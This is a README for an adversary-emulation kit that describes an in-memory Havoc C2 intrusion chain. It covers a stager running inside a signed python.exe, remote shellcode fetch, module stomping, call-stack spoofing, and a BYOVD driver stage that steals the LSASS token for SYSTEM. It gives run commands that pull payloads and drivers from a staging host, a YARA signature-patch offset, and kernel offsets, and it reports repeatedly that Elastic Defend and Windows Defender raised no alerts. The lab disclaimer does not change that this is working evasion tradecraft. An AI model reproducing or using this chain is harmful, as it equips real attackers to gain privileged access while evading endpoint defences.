# quiet-ledger

APT-style end-to-end emulation kit for authorized lab testing. It builds on the
loader techniques from `edrEvasionLab` and adds a signed-runtime stager, a
network payload fetch, and C2 transport blending.

> **Disclaimer** — For authorized security testing and educational use only.
> Run only in isolated lab VMs that you own or have explicit permission to test.

## Architecture

```
stage1/      Signed-runtime stager (runs under signed python.exe)
loader/      In-memory COFF/BOF loader + load_payload BOF (WinINet fetch -> module stomp -> CreateThread)
c2/          HTTPS listener / redirector and SMB fallback notes
validation/  Elastic alert checks and cleanup helpers
```

## Flow

1. Victim runs the signed runtime host (e.g. `python.exe`) with `stage1/agent.py`.
2. `agent.py` loads `loader/load_payload.x64.o` into memory using `loader/bof_loader.py`.
3. The BOF downloads the configured payload URL over HTTP(S) into memory (no payload on disk).
4. The BOF stomps the payload into `mscordacwks.dll!CLRDataCreateInstance`
   (non-System32, `LoadLibraryEx DONT_RESOLVE_DLL_REFERENCES`) and starts a thread.
5. The payload (customized + signature-patched Havoc shellcode) connects back to the C2 listener.

## Usage (lab)

```powershell
# host payload over HTTP(S) (Kali or any staging host), then on target:
python.exe stage1\agent.py http://<staging-host>:8080/havoc_patched.bin
```

The payload is fetched in memory only; `agent.py` keeps the signed host process
alive after the BOF returns.

## Validation

Tested in an isolated lab against **Elastic Defend 9.6.2** (Detection mode,
endpoint protections enabled) on Windows 11:

- `stage1/agent.py` (running inside signed `python.exe`) loads `loader/load_payload.x64.o`
  in memory, fetches the customized + signature-patched Havoc payload over HTTP,
  stomps it into `mscordacwks.dll!CLRDataCreateInstance`, spoofs the
  `NtProtectVirtualMemory` / `CreateThread` call stacks and starts the payload thread.
- Havoc C2 session established (process `python.exe`) with **no Elastic runtime alerts**.
- Note: an initial version triggered `Shellcode Execution via Python Script` because
  `init_spoof()` allocated the Patch blob with an RWX `VirtualAlloc` (`unbacked_rwx`,
  `allocate_shellcode`). Fixed by executing the embedded patch blob directly from
  the BOF image (no RWX allocation).
- HTTPS listener payload (`Havoc` `Https` listener, port 443), YARA-patched at
  `0xc31` (656 rules -> 0 matches), stage1 -> Havoc session, no Elastic alert.
- SMB pivot: `Smb` listener (`Pipe Name: msagent`), YARA-patched payload opened
  the named pipe; `pivot connect 127.0.0.1 msagent` from the HTTPS session
  connected to the pivot agent (child session) with no Elastic alert.

## BYOVD stage (optional, isolated lab)

`stage1/byovd_agent.py` is an optional BYOVD stage running inside the same signed
`python.exe` host. It fetches a signed vulnerable driver (tested with APSoft
PCIScope `PSKD64.SYS` from the real-BYOVD lab), verifies its SHA-256, registers
and starts it as a kernel service, then runs `loader/pskd.x64.o` in memory via
`loader/bof_loader.py` to perform a token swap. The service is deleted in the
cleanup path and the driver file is scheduled for deletion on reboot.

```powershell
python.exe stage1\byovd_agent.py <driver_url_or_local_path> --target cmd.exe --source lsass.exe
```

Combined chain: add `--havoc-url <shellcode_url>` to load
`loader/load_payload.x64.o` after the BYOVD token swap. The agent cleans up
the service/driver file and then holds the signed host process alive for the
Havoc payload thread.

The BOF accepts EPROCESS offsets at runtime (`i:<links> i:<token> i:<image>`),
and `byovd_agent.py` selects a build profile automatically (validated for
Windows 10 22H2 build 19045) or accepts `--offsets links,token,image` for other
builds. The tested driver binary is not stored in this repository; only the BOF
and agent code are included. Use only in a disposable snapshot with a target
`cmd.exe` window already open. See the private `badnuts` lab for driver
provenance and detection notes.

Lab validation (isolated Windows 10 22H2): the agent fetched/copied the driver,
verified its SHA-256, created and started `WinSysInfo`, executed `pskd.x64.o`
via `bof_loader.py`, swapped the LSASS token into the target `cmd.exe`
(`whoami` -> `nt authority\system`), deleted the service, and scheduled the
staged driver file for deletion on reboot. No Elastic Defend or Windows
Defender alert was reported during this integrated stage test.

Remote-fetch path was also validated: `byovd_agent.py` downloaded
`WinSysInfo.sys` over HTTP from a local staging server, verified the SHA-256,
loaded the service, ran the BOF (`PID cmd.exe` matched the visible elevated
`cmd.exe`), swapped the LSASS token (`whoami` -> `nt authority\system`),
deleted the service, and scheduled the staged driver file for deletion on
reboot. No Elastic Defend (Kibana) alert and no Windows Defender alert was
detected for this remote-fetch run.

The runtime-offset path was validated on Windows 10 22H2 build 19045: the
agent selected `links=0x448 token=0x4B8 image=0x5A8`, passed them to the BOF,
matched the target `cmd.exe` PID, swapped the token (`whoami` ->
`nt authority\system`), and produced no Elastic Defend or Windows Defender
alert in the test window.

Cross-VM staging was also validated with the driver hosted on a Kali VM
(`192.168.21.73:8080`): the Windows VM (`192.168.9.186`) fetched
`WinSysInfo.sys` over HTTP (Kali server log: `GET /WinSysInfo.sys HTTP/1.1 200`),
verified the SHA-256, loaded the service, applied the runtime offsets, swapped
the token (`whoami` -> `nt authority\system`), and cleaned up the service and
staged file. No Elastic Defend or Windows Defender alert was observed during
this real-staging run either.

## Status

- [x] `loader/load_payload.c` + `build_bof.bat` + `loader/bof_loader.py`
- [x] `stage1/agent.py`
- [x] Validated against Elastic Defend (Detection mode) with patched Havoc payload
- [x] HTTPS listener payload (443) and SMB pivot fallback validated against Elastic
- [x] Optional BYOVD stage (`stage1/byovd_agent.py` + `loader/pskd.x64.o`) in lab
- [ ] C2 external redirector (Caddy/Nginx) in front of the HTTPS listener
- [ ] Validation script (Elastic alerts before/after, cleanup)
